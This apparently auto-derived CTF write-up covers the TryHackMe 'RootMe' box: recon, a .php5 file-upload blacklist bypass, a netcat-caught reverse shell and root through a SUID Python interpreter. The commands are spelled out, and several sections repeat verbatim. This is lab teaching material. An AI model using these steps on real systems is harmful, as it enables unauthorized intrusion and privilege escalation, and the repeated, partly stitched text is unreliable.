# RootMe

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-83BE2B0A483497B1`
> Repository: Aymwvn/CTF-Writeups
> Original path: web/thm_rootme/README.md
> Source: https://github.com/Aymwvn/CTF-Writeups/blob/ab5c7caad986ebdfcc99c1677aea89f82f12d053/web/thm_rootme/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `file_upload`
**Platform:** TryHackMe
**Difficulty:** easy

## Description

A classic, no-guided-tasks beginner CTF box: a web upload form with a naive blacklist filter is the entire foothold, followed by a straightforward SUID-binary privilege escalation. Good box for drilling the *exact* mental checklist that applies to almost every file-upload vulnerability found in the wild — filter type, filter scope, and what the server will actually execute.

## Concept

A classic, no-guided-tasks beginner CTF box: a web upload form with a naive blacklist filter is the entire foothold, followed by a straightforward SUID-binary privilege escalation. Good box for drilling the *exact* mental checklist that applies to almost every file-upload vulnerability found in the wild — filter type, filter scope, and what the server will actually execute.

## Objective

A classic, no-guided-tasks beginner CTF box: a web upload form with a naive blacklist filter is the entire foothold, followed by a straightforward SUID-binary privilege escalation. Good box for drilling the *exact* mental checklist that applies to almost every file-upload vulnerability found in the wild — filter type, filter scope, and what the server will actually execute.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 8/8 snippets parsed; none executed.

## Indicators

- Web Directory Enumeration (gobuster) File Upload Filter Bypass Blacklist vs. Whitelist Filtering PHP Reverse Shells Netcat Listeners PTY Shell Upgrades SUID Binary Enumeration SUID

## Tools

nmap, gobuster, dirb, netcat, python, file

## Phases

### recon: 1. Nmap Scan

Minimal attack surface: SSH and a web server. No credentials for SSH yet, so the web server is the obvious starting point.

```bash
nmap -sV -O {target_ip}
```

**Expected:** 22/tcp  open  ssh   OpenSSH 8.2p1 Ubuntu 4ubuntu0.13
80/tcp  open  http  Apache httpd 2.4.41 (Ubuntu)

### enumeration: 2. Directory Enumeration

panel and uploads together are an immediate tell: a file upload feature (panel) and a directory that likely serves whatever gets uploaded to it (uploads) — exactly the pairing needed for a classic upload-to-RCE chain.

```bash
gobuster dir -u http://{target_ip}/ -w /usr/share/wordlists/dirb/big.txt
```

**Expected:** css       (Status: 301)
js        (Status: 301)
panel     (Status: 301)
uploads   (Status: 301)

### exploitation: 5. First Upload Attempt — Blocked

Perform the documented 5. First Upload Attempt — Blocked step.

**Expected:** PHP não é permitido!

### exploitation: 6. Bypassing the Filter — Renaming to `.php5`

Since the filter's error message explicitly calls out "PHP" by extension rather than by content inspection, testing an alternate PHP-executable extension is the obvious next move. Renaming to php-reverse-shell.php5 and re-uploading: The blacklist only checked for the literal .php string — .php5 sailed straight through, and Apache's mod_php handler executes it identically to a normal PHP file.

**Expected:** Index of /uploads
php-reverse-shell.php5   5.4K

### exploitation: 7. Catching the Reverse Shell

With a nc listener already running on the attacking machine: Then triggering the payload by browsing to http://{target_ip}/uploads/php-reverse-shell.php5: Shell access as www-data — the web server's own low-privilege service account.

```bash
nc -lvp 4444
```

**Expected:** listening on [any] 4444 ...
connect to [{target_ip}] from {target_ip} [{target_ip}] 45102
uid=33(www-data) gid=33(www-data) groups=33(www-data)

### flag_recovery: 8. Finding `user.txt`

Perform the documented 8. Finding `user.txt` step.

```bash
find / -name user.txt 2>/dev/null
cat /var/www/user.txt
```

### privilege_escalation: 9. Upgrading the Shell and Enumerating SUID Binaries

The raw nc-caught shell is non-interactive and awkward to work in, so upgrading it first: Then hunting for privilege escalation paths: Among the expected system binaries (sudo, passwd, newgrp, chsh, etc.), one entry stands out: A SUID-flagged Python interpreter is a near-guaranteed privilege escalation path — interpreters can trivially execute arbitrary code, and here that code runs with root's effective privileges thanks to the SUID bit.

```bash
python -c 'import pty;pty.spawn("/bin/bash")'
```

### privilege_escalation: 9. Upgrading the Shell and Enumerating SUID Binaries (command 2)

The raw nc-caught shell is non-interactive and awkward to work in, so upgrading it first: Then hunting for privilege escalation paths: Among the expected system binaries (sudo, passwd, newgrp, chsh, etc.), one entry stands out: A SUID-flagged Python interpreter is a near-guaranteed privilege escalation path — interpreters can trivially execute arbitrary code, and here that code runs with root's effective privileges thanks to the SUID bit.

```bash
find / -user root -perm /4000 2>/dev/null
```

### privilege_escalation: 9. Upgrading the Shell and Enumerating SUID Binaries (command 3)

The raw nc-caught shell is non-interactive and awkward to work in, so upgrading it first: Then hunting for privilege escalation paths: Among the expected system binaries (sudo, passwd, newgrp, chsh, etc.), one entry stands out: A SUID-flagged Python interpreter is a near-guaranteed privilege escalation path — interpreters can trivially execute arbitrary code, and here that code runs with root's effective privileges thanks to the SUID bit.

```bash
/usr/bin/python2.7
```

### privilege_escalation: 10. Root Shell and `root.txt`

Root confirmed. The -p flag on os.execl's spawned shell preserves the effective privileges inherited from the SUID Python binary, the same principle covered in the Madness writeup's bash -p step — without it, the spawned shell would silently drop back to www-data's real UID.

```bash
/usr/bin/python2.7 -c 'import os; os.execl("/bin/sh", "sh", "-p")'
whoami
cat /root/root.txt
```

**Expected:** # whoami
root
# cat /root/root.txt

## Lessons Learned

- Blacklist filters lose to enumeration, every time.
- The filter here checked for exactly one string (.php) and nothing else — a single alternate extension (.php5) was the entire bypass.
- Any file-upload defense that isn't validating actual file *content* (magic bytes, MIME sniffing server-side) rather than just the filename is fundamentally guessable.
- The filter's rejection text ("PHP não é permitido!") directly confirmed what was being blocked and how — a genuinely helpful signal for narrowing down the bypass approach instead of blindly guessing.
- gobuster pairing (panel + uploads) is a pattern worth recognizing on sight.
- A form to submit files plus a directory that serves them is the textbook shape of an upload-to-RCE chain — worth prioritizing over other discovered paths.

## Source

- Repository: `Aymwvn/CTF-Writeups`
- Path: `web/thm_rootme/README.md`
- Commit: `ab5c7caad986ebdfcc99c1677aea89f82f12d053`
- URL: https://github.com/Aymwvn/CTF-Writeups/blob/ab5c7caad986ebdfcc99c1677aea89f82f12d053/web/thm_rootme/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
